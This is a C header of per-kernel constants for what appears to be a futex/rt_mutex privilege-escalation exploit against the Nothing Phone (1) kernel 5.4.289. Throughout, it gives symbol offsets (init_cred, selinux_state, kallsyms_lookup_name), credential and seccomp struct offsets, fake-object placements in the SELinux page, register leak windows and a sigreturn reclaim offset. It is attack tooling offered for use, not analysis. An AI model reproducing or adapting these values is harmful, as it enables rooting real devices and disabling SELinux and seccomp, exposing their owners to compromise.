/* kernel_offsets.h - per-kernel values for Nothing Phone (1) / A063 / Spacewar
 *
 * Target kernel: 5.4.289-qgki-g49c0dcb3dc63
 * Nothing OS 3.2 V3.2-260618-1045, Android 15, SPL 2026-07-01, 4 KB pages
 * Source: NothingOSS/android_kernel_msm-5.4_nothing_sm7325 (sm7325/v/mr, 5.4.289)
 * Exact build commit 49c0dcb3dc63 is not published; offsets below were derived
 * from the stock boot.img (vmlinux.elf reconstructed via vmlinux-to-elf).
 *
 * Derivation:
 *   1. boot.img -> raw ARM64 Image -> vmlinux.elf (176,328 symbols, KALLSYMS_ALL)
 *   2. symbol offset = nm address - LINK_TEXT (_text = 0xffffffc010080000)
 *   3. struct offsets from disassembly of get_task_cred / commit_creds /
 *      rt_mutex_adjust_prio_chain
 *   4. leak windows are instruction offsets relative to function start, from
 *      disassembly of task_state / futex_wait_requeue_pi / sel_read_enforce
 *   5. sigreturn stamp offset from stack-frame delta between the futex syscall
 *      chain and the rt_sigreturn -> restore_fpsimd_context chain
 */
#ifndef GHOSTLOCK54_KERNEL_OFFSETS_SPACEWAR_H
#define GHOSTLOCK54_KERNEL_OFFSETS_SPACEWAR_H

#include <stdint.h>

/* ---------------- 1. target kernel ---------------- */
#define KERNEL_VERSION_STR "5.4.289-qgki-g49c0dcb3dc63"

/* ---------------- 2. link address / KASLR ---------------- */
#define LINK_TEXT              UINT64_C(0xffffffc010080000)
#define TEXT_BASE_ALIGN_MASK   UINT64_C(0x1fffff)  /* 2 MB text-base alignment */
#define TEXT_BASE_OFFSET       UINT64_C(0x80000)   /* TEXT_OFFSET / _text bias */

/* ---------------- 3. symbol offsets (relative to _text) ---------------- */
#define OFF_INIT_TASK              UINT64_C(0x277f840)  /* init_task */
#define OFF_INIT_CRED              UINT64_C(0x278c3f8)  /* init_cred */
#define OFF_SELINUX_STATE          UINT64_C(0x2963000)  /* selinux_state (.bss.rtic) */
#define OFF_LOG_BUF                UINT64_C(0x2978e14)  /* __log_buf */
#define OFF_TASK_STATE             UINT64_C(0x563f08)   /* task_state (fs/proc/array.c) */
#define OFF_FUTEX_WAIT_REQUEUE_PI  UINT64_C(0x34105c)   /* futex_wait_requeue_pi */
#define OFF_SEL_READ_ENFORCE       UINT64_C(0x6cedd4)   /* sel_read_enforce$031334d55f457188185b705571d134bf */
#define OFF_KALLSYMS_LOOKUP_NAME   UINT64_C(0x350638)   /* kallsyms_lookup_name */

/* ---------------- 4. struct offsets ---------------- */
#define TASK_REAL_CRED_OFF         UINT64_C(0x800)  /* task_struct->real_cred (commit_creds ldr [x21,#2048]) */
#define TASK_CRED_OFF              UINT64_C(0x808)  /* task_struct->cred (commit_creds ldr [x21,#2056]) */
#define CRED_UID_OFF               UINT64_C(0x04)   /* cred->uid */
#define TASK_SECCOMP_OFF           UINT64_C(0x8d0)  /* task_struct->seccomp (__secure_computing ldr w9,[x8,#2256]) */
#define LOG_BUF_ALIGN_MASK         UINT64_C(0xffff) /* __log_buf 64K alignment mask (write value) */

/* selinux_state lives at page offset 0; sizeof(struct selinux_state) == 0x20.
 * The remainder of the 4K page is linker padding (next symbol is
 * empty_zero_page at +0x1000), so it is a safe fake-object workspace. */
#define SELINUX_GHOST_TASK_OFF     UINT64_C(0x20)   /* fake task_struct base */
#define SELINUX_FAKE_LOCK_OFF      UINT64_C(0xa00)  /* first (settle) fake rt_mutex */

/* ---------------- 5. futex fake lock windows (selinux_state + N) ---------------- */
/* struct rt_mutex is ~0x20 bytes (DEBUG_RT_MUTEXES/LOCKDEP off); 0x80 spacing.
 * Fake task fields (base = page+0x20):
 *   prio 0x7c -> page+0x9c, pi_lock 0x8f4 -> page+0x914,
 *   pi_waiters 0x900..0x910 -> page+0x920..0x930, pi_blocked_on 0x918 -> page+0x938
 * all below 0xa00. */
#define FUTEX_FAKE_LOCK_WINDOWS { \
    0xa80, 0xb00, 0xb80, 0xc00, 0xc80, \
    0xd00, 0xd80, 0xe00, 0xe80, 0xf00, \
}

/* ---------------- 6. leak code windows (relative to function start) ---------------- */
/* task_state: x3 = task until +0x24 (mov x26,x3); x26 = task until clobbered at +0x328 */
#define LEAK_TASK_WIN_END          UINT64_C(0x328)
#define LEAK_TASK_REG_SPLIT        UINT64_C(0x24)
/* task_state: x20 = cred from +0x90 (mov x20,x0 after get_task_cred) to +0x3e0 (restore) */
#define LEAK_CRED_WIN_START        UINT64_C(0x94)
#define LEAK_CRED_WIN_END          UINT64_C(0x3e0)
/* futex_wait_requeue_pi: frame sub sp,#0x1a0 at +0x00; epilogue add sp at +0x354;
 * blocks at +0x35c..+0x57c still run inside the same frame (not sampled conservatively). */
#define LEAK_WAITER_WIN_START      UINT64_C(0x04)
#define LEAK_WAITER_WIN_END        UINT64_C(0x354)
#define LEAK_WAITER_SP_OFF         UINT64_C(0x1a0)  /* sp + 0x1a0 = syscall call-site sp */
/* sel_read_enforce: +0x54 ldr x8,[x8,#104] (fsi->state), +0x58 ldrb w3,[x8,#1] */
#define LEAK_SELINUX_WIN_START     UINT64_C(0x54)
#define LEAK_SELINUX_WIN_END       UINT64_C(0x5c)
#define LEAK_PAGE_MASK             UINT64_C(0xfff)

/* ---------------- 7. waiter stack offsets ---------------- */
/* futex_wait_requeue_pi frame 0x1a0; rt_waiter initialized at sp+0x98
 * (rt_mutex_init_waiter(&rt_waiter) at +0x108: add x0, sp, #0x98).
 * k_waiter = syscall_sp - WAITER_FROM_SYSCALL_SP = (futex_sp + 0x1a0) - 0x108. */
#define WAITER_FROM_SYSCALL_SP     UINT64_C(0x108)

/* ---------------- 8. sigreturn -> waiter reclaim offset ---------------- */
/* Stack deltas from SP0 (pt_regs base, sizeof(pt_regs) == 0x140):
 *   futex chain: el0_svc_handler 0x10 + el0_svc_common 0x40 +
 *                __arm64_sys_futex 0x70 + do_futex 0x20 + futex_wait_requeue_pi 0x1a0
 *                -> futex_sp = SP0 - 0x280; rt_waiter = futex_sp + 0x98 = SP0 - 0x1e8.
 *   rt_sigreturn chain: el0_svc_handler 0x10 + el0_svc_common 0x40 +
 *                __arm64_sys_rt_sigreturn 0x30 + restore_sigframe 0x60 +
 *                restore_fpsimd_context 0x30 (saved regs) + 0x220 (local fpsimd)
 *                -> local fpsimd.vregs base = SP0 - 0x330.
 * delta = 0x330 - 0x1e8 = 0x148.  (OPPO 5.4.254 hardcoded 0x108 does NOT apply.) */
#define SIGRETURN_STAMP_OFF        UINT64_C(0x148)

#endif /* GHOSTLOCK54_KERNEL_OFFSETS_SPACEWAR_H */
